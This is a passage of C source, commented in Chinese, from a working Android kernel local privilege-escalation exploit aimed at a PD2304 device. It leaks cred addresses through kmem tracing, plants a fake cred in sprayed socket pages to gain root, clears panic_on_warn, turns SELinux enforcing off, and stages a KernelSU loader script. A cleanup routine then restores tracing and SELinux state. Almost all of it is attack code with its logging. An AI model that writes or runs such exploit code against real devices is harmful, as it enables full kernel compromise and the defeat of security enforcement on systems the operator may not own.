			 * 为何必要：kmem_cache_alloc 记录进【发生分配的那个 CPU】的 per-CPU
			 * 缓冲。本机只读自己 cpu 的时候，调度器把子进程挪走一次就什么都
			 * 抓不到；现在 read_all_cpus() 已经全读，pin() 变成双保险。
			 */
			pin(g_cpu);
			close(go[1]);
			close(st[0]);
			/*
			 * 先把两端 F_DUPFD 到 20 以上再 dup2 到 3/4。
			 *
			 * 【这里曾是一个潜伏的死局】原来直接 dup2(go[0], 3) 然后
			 * close(go[0])：万一 go[0] 恰好就是 3（完全可能，看当时
			 * 打开了多少个 fd），dup2 是空操作，紧接着的 close(go[0])
			 * 就把刚设好的 fd 3 关掉了，子进程下一行 read(3,...) 直接
			 * EBADF -> _exit(131)，父进程只看到“没回报”。
			 * 参考实现的 leak_cred() 用 F_DUPFD 绕开，这里照抄。
			 */
			{
				int g2 = fcntl(go[0], F_DUPFD, 20);
				int s2 = fcntl(st[1], F_DUPFD, 20);

				if (g2 < 0 || s2 < 0)
					_exit(125);
				close(go[0]);
				close(st[1]);
				if (dup2(g2, 3) < 0 || dup2(s2, 4) < 0)
					_exit(119);
				close(g2);
				close(s2);
			}
			/*
			 * 【不再 exec】
			 *
			 * 以前这里是 execl("/proc/self/exe", ...) 换一个新映像，理由是“exec 会
			 * 走一次 prepare_creds，给子进程一份私有的真 cred”。但 exec 这条
			 * 路径上实测会出现【两个】同尺寸同调用点的 cred 分配（例如 ptr
			 * …b600 与 …b780，low21 都是 0x1aee8c），从 trace 上根本分不出
			 * 哪个是 exec 后活着的 —— 日志里那个 “歧义：2 个候选，拒写” 就是它。
			 *
			 * fork() 已经满足全部条件：copy_creds() 本身就调 prepare_creds()，
			 * 给新任务分一个全新的 cred，并且 p->cred = p->real_cred = get_cred(new)
			 * —— cred 与 real_cred 一致，正是后面 commit_creds 里
			 * BUG_ON(task->cred != old) 所要求的。
			 *
			 * 而且 copy_process() 是在【调用者（父进程）的上下文】里跑的，
			 * 所以这次 cred 分配的 trace pid 是【父进程】，而它指向的对象
			 * 正是子进程的 cred。于是：窗口里 pid==父进程 的 0xb8 分配
			 * 有且只有一个 —— 歧义从根上消失。
			 */
			_exit(wait_child_main(g_leak_mode));
		}
		if (p < 0) {
			trace_stop();
			return 0;
		}
		close(go[0]);
		close(st[1]);
		if (read_int_timeout(st[0], &hello, 4000) == 0 &&
		    hello == CHILD_HELLO) {
			usleep(60000);
			trace_stop();
			/*
			 * 读全 CPU，不只 g_cpu：见 read_all_cpus() 的注释。
			 * 子进程的 cred 是在它自己被调度到的那一刻的 CPU 上分的，
			 * 只读 cpu2 等于把结果押在调度器上。
			 */
			n = read_all_cpus(raw, 48u << 20);
			logf("[cred] raw=%ld（全 CPU 合并；cred 按父 pid=%d 筛，"
			     "copy_creds 跑在父上下文；child=%d）\n", n,
			     (int) getpid(), (int) p);
			if (n > 0) {
				tc = scan_task_allocs(raw, (size_t) n,
						      (int) getpid(), &task);
				/* copy_creds() 跑在父上下文：这份 cred 就是子进程的 */
				c = scan_cred_allocs(raw, (size_t) n, (int) getpid(),
						     &site, &R);
				/*
				 * 假如本机这份内核的 copy_creds 记录的是子 pid（不太可能，
				 * trace 的 pid 就是 current->pid），再用子 pid 扫一次。
				 * 两个都空说明这一发根本没抓到，不是 pid 选错。
				 */
				if (c == 0)
					c = scan_cred_allocs(raw, (size_t) n, (int) p,
							     &site, &R);
			}
			/*
			 * ===== 窗口 B（兜底，只在窗口 A 没拿到时跑）=====
			 *
			 * 主路径已经是“只 fork 不 exec”，窗口 A 里 pid==父进程 的 0xb8
			 * 分配就是子进程的 cred，正常不会歧义。这里只在窗口 A
			 * 一无所获时才跑，用来区分两种可能：
			 *   hits>0 -> 真能分配，那就是窗口 A 没盖到；
			 *   hits=0 -> 内核把“设成同一个 uid”的 setresuid 短路了。
			 *
			 * 窗口 B 人为制造一次【唯一】的 cred 分配：发 'P'，子进程执行
			 * setresuid(getuid(),getuid(),getuid())。这个系统调用 5.15 里
			 * 只要三个参数不同时为 -1 就会走 prepare_creds() + commit_creds()，
			 * 而设成自己的 uid 是永远合法的（纯 DAC，不需 CAP_SETUID）。
			 * 于是：窗口里唯一一次 cred_jar 分配 = 子进程现在的活 cred。
			 *
			 * 还有一个附带好处：commit_creds 会把 cred 和 real_cred 同时指向
			 * 新对象，两者一致 —— 这正好满足后面 setresuid(0,0,0) 时
			 * commit_creds 里 BUG_ON(task->cred != old) 的前提。
			 */
			if (R)
				goto have_cred;
			memset(&rp, 0, sizeof(rp));
			trace_start();
			if (write(go[1], "P", 1) == 1 &&
			    read_st_report(st[0], &rp, 3000) == 0) {
				usleep(20000);
				trace_stop();
				nb = read_all_cpus(raw, 48u << 20);
				if (nb > 0) {
					cb = scan_cred_allocs(raw, (size_t) nb, (int) p,
							      &siteB, &RB);
				}
				logf("[cred] 窗口B: setresuid(%d)=%d/%d nb=%ld hits=%d "
				     "cred=%#llx site_low=%#llx\n", rp.uid,
				     rp.setuid_ret, rp.setuid_errno, nb, cb, RB,
				     siteB & 0x1fffffULL);
				if (cb == 1 && RB) {
					R = RB;
					site = siteB;
				} else {
					logf("[cred] [!] 窗口B 没拿到唯一候选（hits=%d）%s\n",
					     cb, cb > 1 ? "，仍歧义" :
						 ", setresuid 可能没分配到 cred；用窗口A 兜底");
				}
			} else {
				trace_stop();
				logf("[cred] [!] 窗口B 握手失败\n");
			}
have_cred:
			if (R) {
				*out_pid = p;
				*out_go = go[1];
				*out_st = st[0];
				*task_out = task;
				logf("[cred] attempt=%d child=%d cred=%#llx "
				     "task=%#llx recs=%d task_recs=%d\n",
				     attempt, (int) p, R, task, c, tc);
				return R;
			}
			logf("[cred] attempt=%d child=%d R=%#llx task=%#llx "
			     "recs=%d task_recs=%d failed\n", attempt, (int) p,
			     R, task, c, tc);
		} else {			/* 握手都没成：跟 trace 无关，是子进程自己没起来 */
			logf("[cred] attempt=%d child=%d 握手失败（hello=%#x 期望 %#x）\n",
			     attempt, (int) p, hello, CHILD_HELLO);
		}
		close(go[1]);
		close(st[0]);
		kill(p, SIGKILL);
		waitpid(p, NULL, 0);
		trace_stop();
	}
	return 0;
}

static int probe_child_uid(int go_fd, int st_fd, int *uid_out)
{
	struct child_report rep;
	struct pollfd pf = {.fd = st_fd, .events = POLLIN};
	char cmd = 'R';
	ssize_t n;
	int pr;

	/*
	 * 【为什么要逐级打 errno】
	 *
	 * 旧版只返 -1，于是“write 失败 / poll 超时 / read 短读 / magic 错”
	 * 四种完全不同的原因长得一模一样。其中最重要的一种：
	 *   write 返回 -1 且 errno == EPIPE(32)
	 * 那说明【管道读端已关】（子进程已死）—— 跟 cred / SELinux 无关。
	 * 之前却一律当成“cred 坏了”。必须分开。
	 */
	errno = 0;
	if (write(go_fd, &cmd, 1) != 1) {
		logf("[probe] write(go_fd=%d) 失败 errno=%d (%s)%s\n", go_fd,
		     errno, strerror(errno),
		     errno == EPIPE ? " <- EPIPE：读端已关，子进程已死" : "");
		return -1;
	}
	errno = 0;
	pr = poll(&pf, 1, 5000);
	if (pr <= 0) {
		logf("[probe] poll 超时 rc=%d revents=%#x errno=%d (%s)\n", pr,
		     pf.revents, errno, strerror(errno));
		return -1;
	}
	errno = 0;
	n = read(st_fd, &rep, sizeof(rep));
	if (n != (ssize_t) sizeof(rep)) {
		logf("[probe] read(st_fd=%d) 短读 n=%zd/%zu errno=%d (%s)\n",
		     st_fd, n, sizeof(rep), errno, strerror(errno));
		return -1;
	}
	logf("[probe] 收到报告 magic=%#x uid=%d euid=%d\n", rep.magic,
	     rep.uid, rep.euid);
	if (rep.magic != CHILD_MAGIC) {
		logf("[probe] magic 不匹配（期望 %#x）\n", CHILD_MAGIC);
		return -1;
	}
	*uid_out = rep.uid;
	return 0;
}

/* ============================ 各模式 ============================ */

static int read_first_line(const char *path, char *out, size_t cap)
{
	FILE *f = fopen(path, "r");
	int n = -1;

	out[0] = 0;
	if (!f)
		return -1;
	if (fgets(out, (int) cap, f)) {
		out[strcspn(out, "\r\n")] = 0;
		n = (int) strlen(out);
	}
	fclose(f);
	return n;
}

static int stage_write(unsigned long long target, int mode, const char *what,
		       unsigned char *raw, int max_attempts,
		       struct plant_res *out);

static unsigned long long g_panic_addr;   /* --panic-addr：用户确认过的 panic_on_warn 运行时基址 */

/*
 * panic_on_warn 必须为 0，否则整个 fake 链路做不了。
 *
 * 为何必须：fake cred 的节点是【自指】的（c[0] = node），这样
 * rb_next() 才会返 NULL、树只被 del 一次；代价是 RB_EMPTY_NODE(node) 为真，
 * timerqueue_del() 开头的 WARN_ON_ONCE 一定会响。
 * panic_on_warn=1 时那一发 WARN 就是直接重启，没有日志、没有 oops。
 *
 * 为何不默认写：nm 里 `panic_on_warn` 标的是 T（text），而 ghostkey.c 里
 * 旧的常量是 0xffffffc00a1cae08（两者相差 0xbd00008）。两个都不像确定值，
 * 而写错 .text 的代价是内核直接挂。所以必须由人确认后再给 --panic-addr。
 */
static int clear_panic_on_warn(unsigned char *raw)
{
	char b[16];
	int pv = -1;

	if (read_first_line("/proc/sys/kernel/panic_on_warn", b, sizeof b) < 0) {
		logf("[!] 读不到 panic_on_warn，无法判断，不做 fake\n");
		return -1;
	}
	pv = atoi(b);
	if (pv == 0) {
		logf("[+] panic_on_warn 已经是 0，不需要清\n");
		return 0;
	}
	if (!g_panic_addr) {
		logf("[!] panic_on_warn=%d，而 fake cred 一定会吃 WARN_ON_ONCE\n",
		     pv);
		logf("[!] \n");
		logf("[!] panic_on_warn=1 时那一发 WARN 直接重启，无日志。\n");
		logf("[!] 但 nm 里 panic_on_warn 标的是 T(text)，与 ghostkey.c 的旧常量\n");
		logf("[!] 0xffffffc00a1cae08 不一致 -> 地址未确认，拒绝盲写。\n");
		logf("[!] 模型推出的别名是 0xffffff802ad9ae10。\n");
		logf("[!] 确认后：pd2304plant fake --panic-addr <hex>\n");
		return -1;
	}
	logf("[+] 清 panic_on_warn: target=%#llx\n", g_panic_addr);
	for (int a = 0; a < 6; a++) {
		if (stage_write(g_panic_addr, 0, "panic_on_warn", raw, 1,
				NULL) != 0)
			continue;
		if (read_first_line("/proc/sys/kernel/panic_on_warn", b,
				    sizeof b) < 0)
			break;
		pv = atoi(b);
		logf("  panic_on_warn=%d\n", pv);
		if (pv == 0) {
			logf("[+] PROVEN: panic_on_warn 0\n");
			return 0;
		}
	}
	logf("[-] panic_on_warn 还是 %d -> 地址错，不能上 fake cred\n", pv);
	return -1;
}

static int selinux_enforce(void)
{
	char b[16];

	if (read_first_line("/sys/fs/selinux/enforce", b, sizeof b) < 0)
		return -1;
	return atoi(b);
}

/*
 * 扫 /proc 找出还活着的 pd2304plant（父进程 / holder / 卡住的 worker）。
 *
 * 只报告，绝不 kill —— 理由和 miro §2 的 holder 一样，本变体还更重：
 * 父进程握着全部喷洒 socket，它就是那一页的“命”。父进程被 kill -> 页回 buddy
 * -> holder 还挂着指向该页的 task->cred -> 下一次 current_cred() 读已释放页。
 *
 * 判据用 comm 前缀而不是 cmdline：argv 里会带 --then 之类，而且 worker
 * exec 成 sh 之后 comm 已经换了（那时它已用真 cred，不依赖于页）。
 */
static int scan_leftovers(void)
{
	DIR *d = opendir("/proc");
	struct dirent *de;
	int n = 0, self = (int) getpid();

	if (!d)
		return 0;
	while ((de = readdir(d)) != NULL) {
		char p[64], b[64];
		int pid, fd, k;
		char *nl;

		if (de->d_name[0] < '0' || de->d_name[0] > '9')
			continue;
		pid = atoi(de->d_name);
		if (pid == self)
			continue;
		snprintf(p, sizeof p, "/proc/%d/comm", pid);
		fd = open(p, O_RDONLY);
		if (fd < 0)
			continue;
		k = (int) read(fd, b, sizeof b - 1);
		close(fd);
		if (k <= 0)
			continue;
		b[k] = '\0';
		nl = strchr(b, '\n');
		if (nl)
			*nl = '\0';
		if (strncmp(b, "pd2304plant", 11) != 0)
			continue;
		logf("[clean] 残留: pid=%d comm=%s\n", pid, b);
		n++;
	}
	closedir(d);
	return n;
}

/*
 * 找 pin 进程（comm == "pd2304pin"）。
 *
 * 为什么 pin 可以杀、而父进程不行：pin 的 cred 是真的（fork 继承来的
 * uid 2000），退出路径上没有任何指向喷洒页的指针；父进程那一条不一样，
 * 它的退出正是目前的死机点。
 */
static int scan_pins(int *pids, int max)
{
	DIR *d = opendir("/proc");
	struct dirent *de;
	int n = 0, self = (int) getpid();

	if (!d)
		return 0;
	while ((de = readdir(d)) != NULL && n < max) {
		char p[64], b[64];
		int pid, fd, k;
		char *nl;

		if (de->d_name[0] < '0' || de->d_name[0] > '9')
			continue;
		pid = atoi(de->d_name);
		if (pid == self)
			continue;
		snprintf(p, sizeof p, "/proc/%d/comm", pid);
		fd = open(p, O_RDONLY);
		if (fd < 0)
			continue;
		k = (int) read(fd, b, sizeof b - 1);
		close(fd);
		if (k <= 0)
			continue;
		b[k] = '\0';
		nl = strchr(b, '\n');
		if (nl)
			*nl = '\0';
		if (strcmp(b, "pd2304pin") != 0)
			continue;
		pids[n++] = pid;
	}
	closedir(d);
	return n;
}

/* ==================== clean：只清【内核全局】痕迹 ==================== */
/*
 * 【本变体到底需要清什么】
 *
 * 与 miro 那种“常驻 rootd + 一堆子进程”的清理不是一回事。本变体的进程树是
 *     pd2304plant(父，握着 sockets) -> holder(受害进程) -> worker(exec 成 sh)
 * 【2026-12-01 更正】这里原来写“三样东西随进程退出自动消失，不需要 clean”。
 * 那句话只对失败路径成立。fake 成功之后父进程【必须】常驻（park_forever），
 * 因为它的退出路径上有两步会踩已经不在的东西：
 *   _ exit_files 关掉喷洒 socket -> skb 页回 buddy；
 *   _ release_task -> __exit_signal -> exit_itimers 要遍历那些 prefill 的
 *     k_itimer，而其中至少一个对象就落在被我们 skb 覆盖过的那一页上。
 * 实测死机点正是 "[+] holder 退出 exit=0" 之后的这一小段。
 * 所以成功之后那页永远不会回来，只能重启清。
 *
 * 真正【不会自动还原】的只有三项，clean 就是清这三项：
 *   1. selinux_state.enforcing = 0   （stage 1 写进去的，级别最高）
 *   2. tracefs：三个 enable_event trigger + tracing_on + buffer_size_kb=4096
 *   3. /data/local/tmp/ksu_stage.sh 与 pd2304trace.orig
 *   4. rootd 常驻进程（新 root 流程）—— 停掉它，喷射页才回 buddy
 *
 * 【与 miro 的 clean 逐条对照】
 *   miro 那六步里，本变体真需要的只有“tracefs + 文件 + SELinux”，
 *   其余四步都因为架构不同而不适用（对应关系如下）：
 *
 *   ① 杀 khl-locker/khrkill      | 无对应物：pokers 是 P 的子进程，
 *                                | P 退它们就没了，也没有停车循环
 *   ② 清 tracefs                 | ✅ 本函数第 1 项
 *   ③ 查 holder 是否异常常驻     | ✅ 本函数第 4 项（只报告，不杀）
 *   ④ 杀 khleak 系列             | ✅ 只报告，不杀（理由见下）
 *   ⑤ /data/local/tmp 回滚 0777  | 不需要：我们从不 chmod 目录，
 *                                | ksu_stage.sh 本身是 shell 建的
 *   ⑥ 停 rootd                   | 有 rootd_stop，但 fakeshell 不用它
 *   + SELinux enforce=0          | ✅ 本函数第 3 项（miro 只能硬重启）
 *
 * 【绝对不能做的事：kill 还在跑的父进程（无 rootd 时）】
 *   task->cred 指向喷洒页里的假 cred；父进程一死，页回 buddy，任何还拿着这份
 *   假 cred 的进程（root shell / holder）下一次 current_cred() 就是 UAF。
 *
 *   所以 fake 收尾分两条路（见 fake_mode 末尾）：
 *     g_post == P_ROOTD -> 父进程正常 return 0。页在 daemon 手里，
 *                          daemon 的 cred 是真对象，clean 停掉它页就回 buddy。
 *     其余（fake / fakeshell）-> park_forever 常驻，那一页只能重启消失。
 *   这也是 clean 只报告、不杀父进程的原因：杀错一条路就是 UAF。
 *
 * 【顺序为什么是 tracefs -> 删文件 -> SELinux】
 *   SELinux 一恢复 enforcing，SID=kernel 的这个进程在策略里没有任何 allow，
 *   连 unlink 都会被拒。所以把需要权限的动作放最后。
 *
 * 【但这有个前提：ksud 还没把 enforcing 拧回去】
 *   实测（用户在 PD2304 上）：跑完 ksud late-load 之后，enforcing 又变 1。
 *   这不是我们的写被回滚，而是 KSU 自己去改的；效果等同于“本进程当场失能”。
 *   所以 SELinux 这一步要么在 ksud 之前做（但那会直接把 ksud 自己也锁死），
 *   要么交给 ksud 自己提供的 root（KSU 的 su，跑在普通策略域里）：
 *       adb shell su -c 'echo 1 > /sys/fs/selinux/enforce'
 *   两条都不通时，只有硬重启能恢复 —— 与 miro 的结论一致
 *   （miro 的 clean 根本不碰 SELinux，docs/02-cleanup.md §4/§8 #2 明写
 *   “enforcing=0 软重启后仍是 0，只能硬重启”）。
 */
static int run_clean(int argc, char **argv)
{
	int keep_sel = 0;
	int keep_rootd = 0;
	int kill_pin = 0;
	int buf0 = -1, sel0 = -1;
	int rootd_alive = 0, rootd_stopped = 0, npin_seen = 0;

	for (int i = 0; i < argc; i++) {
		if (!strcmp(argv[i], "keep-selinux"))
			keep_sel = 1;
		else if (!strcmp(argv[i], "--kill-pin"))
			kill_pin = 1;
		else if (!strcmp(argv[i], "keep-rootd"))
			keep_rootd = 1;
	}

	logf("[clean] 清 tracefs + 临时文件 + 停 rootd + SELinux\n");
	logf("[clean] 推荐顺序：先在 root shell 里 exit，再跑 clean。\n");
	logf("[clean]   shell 还开着就跑 · 会把你自己的 shell 掉。\n");
	logf("[clean] 别 kill 父进程：它一被 reap 就是那条 exit 链。\n");

	/* 读回原始状态（enable_events() 在跑 exploit 之前记下的） */
	{
		char b[128] = { 0 };
		int fd = open(TRACE_STATE, O_RDONLY);

		if (fd >= 0) {
			int n = (int) read(fd, b, sizeof b - 1);

			close(fd);
			if (n > 0) {
				char *p = strstr(b, "buffer_size_kb=");
				char *q = strstr(b, "selinux_enforce=");

				if (p)
					buf0 = atoi(p + 15);
				if (q)
					sel0 = atoi(q + 16);
			}
		}
		if (buf0 >= 0 || sel0 >= 0)
			logf("[clean] 原始状态：buffer_size_kb=%d selinux_enforce=%d\n",
			     buf0, sel0);
		else
			logf("[clean] 没有 %s\n",
			     TRACE_STATE);
	}

	/* ---- 1. tracefs ---- */
	int tr_ok = 0;

	(void) wr(TR "/tracing_on", "0");
	{
		static const char *off[] = {
			"!enable_event:kmem:kmem_cache_alloc\n",
			"!enable_event:kmem:mm_page_free\n",
			"!enable_event:kmem:mm_page_alloc\n",
		};
		static const char *ev0[] = {
			TR "/events/kmem/kmem_cache_alloc/enable",
			TR "/events/kmem/mm_page_free/enable",
			TR "/events/kmem/mm_page_alloc/enable",
		};

		for (unsigned k = 0; k < sizeof(off) / sizeof(off[0]); k++)
			if (wr(TR "/events/kmem/rss_stat/trigger", off[k]) == 0) {
				logf("[clean] trigger 已移除: %s", off[k] + 14);
				tr_ok++;
			}
		for (unsigned k = 0; k < sizeof(ev0) / sizeof(ev0[0]); k++)
			(void) wr(ev0[k], "0");
		if (!tr_ok)
			logf("[clean] trigger 一个都没删掉：要么本来就没注册上（"
			     "enable_events 当时就 EACCES），要么现在没权限。\n");
	}
	(void) wr(TR "/trace", "\n");
	if (buf0 > 0) {
		char s[32];

		snprintf(s, sizeof s, "%d", buf0);
		if (wr(TR "/buffer_size_kb", s) == 0)
			logf("[clean] buffer_size_kb 还原为 %d\n", buf0);
		else
			logf("[clean] buffer_size_kb 还原失败\n");
	} else {
		logf("[clean] 无原始 buffer_size_kb，保持当前值\n");
	}

	/* ---- 2. 临时文件 ---- */
	{
		static const char *f[] = {
			"/data/local/tmp/ksu_stage.sh",
			TRACE_STATE,
		};

		for (unsigned k = 0; k < sizeof(f) / sizeof(f[0]); k++)
			if (unlink(f[k]) == 0)
				logf("[clean] 已删除 %s\n", f[k]);
			else if (errno != ENOENT)
				logf("[clean] 删不掉 %s：%s\n", f[k], strerror(errno));
	}

	/* ---- 3. rootd（默认停；keep-rootd 跳过） ---- */
	{
		int alive = rootd_probe();

		rootd_alive = alive;
		if (alive)
			logf("[clean] rootd 在跑\n");

		/*
		 * 【先借 rootd 的手还 SELinux】
		 * clean 自己是 uid 2000，没有 CAP_MAC_ADMIN；daemon 是 uid 0 +
		 * FULLCAP（CAP_MAC_ADMIN = bit 33），而此刻还是 permissive，
		 * 所以它能写 /sys/fs/selinux/enforce。这比依赖 KSU 的 su 稳。
		 *
		 * 只在【当前就是 permissive】时才走这条。
		 *
		 * 【2026-12-01 上机实测修正】这里原先写“enforcing 下连 socket 读都会
		 * 被拒”，实测是错的：PD2304 上一次 clean 在 enforce=1 下仍然把 "Q"
		 * 发进去、daemon 自杀成功，打出 "[rootd-stop] 已确认退出"。
		 * 即 socket 上的 send/recv 在 kernel 域里没被拦（被拦的是文件写）。
		 * 但 "-c" 分支要 execve，那个确实过不去（bprm_check_security）。
		 * 所以这个分支的门槛不变，只是理由要改成 execve，不是 socket。
		 */
		if (alive && !keep_sel && sel0 > 0 &&
		    rd_num("/sys/fs/selinux/enforce") == 0) {
			char cmd[160];
			char *av[2];

			snprintf(cmd, sizeof cmd,
				 "echo %d > /sys/fs/selinux/enforce; getenforce", sel0);
			av[0] = (char *) "-c";
			av[1] = cmd;
			logf("[clean] 借 rootd 还原 SELinux -> %d\n", sel0);
			(void) rootd_client(2, av);
			logf("[clean] 回读 enforce=%d\n",
			     rd_num("/sys/fs/selinux/enforce"));
		}

		/*
		 * 为什么 clean 能停一个 uid=0 的 daemon（我们是 uid 2000）：
		 *   daemon 收到 "Q" 后，是【它自己 fork 出来的子进程】去 kill(getppid())。
		 *   那个子进程是 uid 0，不需要 CAP_KILL。
		 */
		if (keep_rootd) {
			logf("[clean] keep-rootd：不停 daemon\n");
		} else if (alive) {
			logf("[clean] 停 rootd …\n");
			(void) rootd_stop();
			/* 以探活为准，不信 rootd_stop 自己的日志 */
			rootd_stopped = !rootd_probe();
			if (!rootd_stopped)
				logf("[clean] [!] daemon 还在 -> 用 KSU 的 su 杀："
				     "su -c 'kill -9 <pid>'\n");
		} else {
			logf("[clean] 没有 rootd 在跑\n");
		}
	}

	/* ---- 4. pin（只在 --kill-pin 时动手） ---- */
	{
		int pids[8];
		int np = scan_pins(pids, 8);

		npin_seen = np;
		if (np == 0) {
			logf("[clean] 没有 pd2304pin。\n");
		} else if (!kill_pin) {
			for (int k = 0; k < np; k++)
				logf("[clean] pin 存活: pid=%d —— 载体页此刻在它手里\n",
				     pids[k]);
			logf("[clean]   要收掉它加 --kill-pin；不加就只报告。\n");
		} else {
			for (int k = 0; k < np; k++) {
				if (kill(pids[k], SIGKILL) == 0)
					logf("[clean] 已 SIGKILL pin pid=%d\n", pids[k]);
				else
					logf("[clean] kill pin pid=%d 失败：%s\n",
					     pids[k], strerror(errno));
			}
			usleep(200000);
			{
				char p[32];
				int left = 0;

				for (int k = 0; k < np; k++) {
					snprintf(p, sizeof p, "/proc/%d", pids[k]);
					if (access(p, F_OK) == 0) {
						logf("[clean] [!] pin pid=%d 仍然存在\n", pids[k]);
						left++;
					}
				}
				if (!left)
					logf("[clean] pin 全部退出，载体页已交还 buddy。\n");
			}
		}
	}

	/*
	 * 必须在动 SELinux 之前数：enforce=1 之后本进程是 SID=kernel，
	 * 策略里对 /proc/<pid> 几乎没有 allow，scan_leftovers() 可能一个都读不到，
	 * 于是“无残留”是假象（而“别 kill 父进程”这个提醒恰恰是最需要的）。
	 */
	int nleft = scan_leftovers();

	/* ---- 5. SELinux（最后做） ---- */
	{
		int want = (sel0 >= 0) ? sel0 : 1;
		int ev = rd_num("/sys/fs/selinux/enforce");

		logf("[clean] SELinux enforce=%d（1=enforcing 0=permissive "
		     "-1=读不到）\n", ev);
		if (keep_sel) {
			logf("[clean] keep-selinux：不动它，系统仍处于 permissive。\n");
		} else if (ev < 0) {
			logf("[clean] 读不到 selinuxfs，无法处理\n");
		} else if (ev == want) {
			logf("[clean] 已是原值（%d），无需改\n", want);
		} else if (wr("/sys/fs/selinux/enforce", want ? "1" : "0") != 0) {
			int ee = errno;

			logf("[clean] 写 enforce=%d 失败：%s\n", want, strerror(ee));
			logf("[clean]   两种可能，看 errno：\n");
			logf("[clean]   ① EPERM\n");
			logf("[clean]   ② EACCES —— 进程已经是 SID=kernel 而 enforcing 已开，\n");
			logf("[clean]      策略里对 kernel 域没有 allow。\n");
			logf("[clean]   ② 尤其常见于【ksud 已经跑过之后】：KSU 一旦加载，往往\n");
			logf("[clean]   会自己把 enforcing 打开，本进程当场就废了。\n");
			logf("[clean]   -> 交给一个【非 kernel 域】的 root 做最后一步：\n");
			logf("[clean]      adb shell su -c 'id; getenforce; "
			     "echo %d > /sys/fs/selinux/enforce; getenforce'\n", want);
			logf("[clean]   这条不通就只能硬重启：内核 RAM 里没有第二个你能用的 root。\n");
			/*
			 * 自动回退：只有 EPERM 有意义（uid=2000 没有 CAP_MAC_ADMIN）。
			 * EACCES 时我们自己就是 SID=kernel，连 execve 都会被拒，
			 * system() 也叫不出 su —— 那种情况只能人工换一个 shell。
			 */
			if (ee == EPERM && access("/system/bin/su", X_OK) == 0) {
				char c2[192];
				int rc2, ev3;

				snprintf(c2, sizeof c2,
					 "/system/bin/su -c 'echo %d > /sys/fs/selinux/enforce'",
					 want);
				logf("[clean] 自动回退：%s\n", c2);
				rc2 = system(c2);
				ev3 = rd_num("/sys/fs/selinux/enforce");
				if (ev3 == want)
					logf("[clean] [+] PROVEN: 经 su 已恢复 %d\n",
					     want);
				else
					logf("[clean] 经 su rc=%d，回读=%d -> 仍不对，手动确认\n",
					     rc2, ev3);
			} else if (ee != EPERM) {
				logf("[clean] 不尝试 su 回退：EACCES 下连 execve 都会被拒。\n");
			}
		} else {
			int ev2 = rd_num("/sys/fs/selinux/enforce");

			if (ev2 == want)
				logf("[clean] [+] PROVEN: SELinux 已恢复 %d"
				     "\n", want);
			else if (ev2 < 0)
				logf("[clean] 写已提交，但回读被拒（SID=kernel 在 "
				     "enforcing 下读 selinuxfs 也要 allow）。\n"
				     "[clean] 请在新开的 adb shell 里 getenforce 确认。\n");
			else
				logf("[clean] [!] 写完回读仍是 %d -> 没生效，请手动确认\n",
				     ev2);
		}
	}

	/* ---- 6. 残留进程（只报告，不杀） ---- */
	{
		int n = nleft;

		if (n > 0)
			logf("[clean] 还剩 %d 个 pd2304plant。\n"
			     "[clean]   fake 成功之后【本来就应该剩 1 个】：父进程 "
			     "park_forever 常驻，\n"
			     "[clean]   socket 还握着假 cred 所在的那一页。这是设计，不是残留。\n"
			     "[clean]   ✗ 绝对不要 kill 它：exit_files 放页 + "
			     "exit_itimers 走已覆盖的 timer 对象，\n"
			     "[clean]     两步都在它的退出路径上，就是原来那次死机。\n"
			     "[clean]   要收掉它只有一条路：重启设备。\n", n);
		else
			logf("[clean] 无 pd2304plant 进程。\n");
	}

	logf("[clean] 完成。实情：\n");
	if (rootd_alive && rootd_stopped)
		logf("[clean]   rootd：已停 -> 喷洒页已回 buddy\n");
	else if (rootd_alive)
		logf("[clean]   rootd：还在跑 -> 页还在它手里，需手动收\n");
	else
		logf("[clean]   rootd：本来就没在跑\n");
	if (npin_seen)
		logf("[clean]   pin：仍在（%d 个），未加 --kill-pin 就不动它\n",
		     npin_seen);
	if (nleft)
		logf("[clean]   pd2304plant：还有 %d 个。若其中有 park 住的父进程，\n"
		     "[clean]     那只确实只能重启收。\n", nleft);
	else
		logf("[clean]   pd2304plant：一个都不剩\n");

	if (!npin_seen && !nleft && !(rootd_alive && !rootd_stopped))
		logf("[clean] => 全清：不用重启，可以直接再跑 pd2304plant root\n");
	return 0;
}

static void write_ksu_script(void)
{
	static const char script[] =
		"#!/system/bin/sh\n"
		"echo \"[ksu] uid=$(id -u) selinux=$(getenforce)\"\n"
		"grep -E '^(Cap|Seccomp)' /proc/self/status\n"
		"KSUD=''\n"
		"for PKG in me.weishu.kernelsu com.rifsxd.ksunext com.sukisu.ultra "
		"com.resukisu.resukisu me.yuki.fina me.yuki.fina.pr; do\n"
		"  APK=$(pm path \"$PKG\" 2>/dev/null | head -1 | cut -d: -f2)\n"
		"  [ -n \"$APK\" ] || continue\n"
		"  C=\"$(dirname \"$APK\")/lib/arm64/libksud.so\"\n"
		"  if [ -x \"$C\" ]; then KSUD=\"$C\"; MANAGER=\"$PKG\"; break; fi\n"
		"done\n"
		"[ -x \"$KSUD\" ] || KSUD=/data/adb/ksu/bin/ksud\n"
		"[ -x \"$KSUD\" ] || KSUD=/data/local/tmp/ksud\n"
		"[ -n \"$MANAGER\" ] || MANAGER=me.weishu.kernelsu\n"
		"if [ ! -x \"$KSUD\" ]; then echo '[ksu] ksud missing'; exit 1; fi\n"
		"echo \"[ksu] ksud=$KSUD manager=$MANAGER\"\n"
		"\"$KSUD\" late-load --allow-shell --package-name \"$MANAGER\"\n"
		"echo \"[ksu] late-load rc=$?\"\n"
		"i=0\n"
		"while [ $i -lt 50 ]; do\n"
		"  grep -q '^kernelsu ' /proc/modules && break\n"
		"  i=$((i+1)); sleep 0.1\n"
		"done\n"
		"if grep -q '^kernelsu ' /proc/modules; then echo KSU_LOADED; "
		"else echo KSU_MISSING; fi\n"
		"\"$KSUD\" susfs load >/dev/null 2>&1\n"
		"echo \"[ksu] enforce=$(getenforce)\"\n";
	int fd = open("/data/local/tmp/ksu_stage.sh",
		      O_WRONLY | O_CREAT | O_TRUNC, 0755);

	if (fd < 0) {
		logf("[-] cannot create ksu_stage.sh: %s\n", strerror(errno));
		return;
	}
	if (write(fd, script, sizeof(script) - 1) !=
	    (ssize_t) (sizeof(script) - 1))
		logf("[-] short write on ksu_stage.sh\n");
	close(fd);
	(void) chmod("/data/local/tmp/ksu_stage.sh", 0755);
}

/*
 * 带重试的一发写入。max_attempts 次内任意一次 ok 就算成功。
 * 注意：每次失败都可能留下一个僵尸（持有悬挂节点），重试等于再冒一次风险 ——
 * 与参考实现的注释一致。
 */
/*
 * g_hold_pages：成功后【不】drain_pool()。
 *
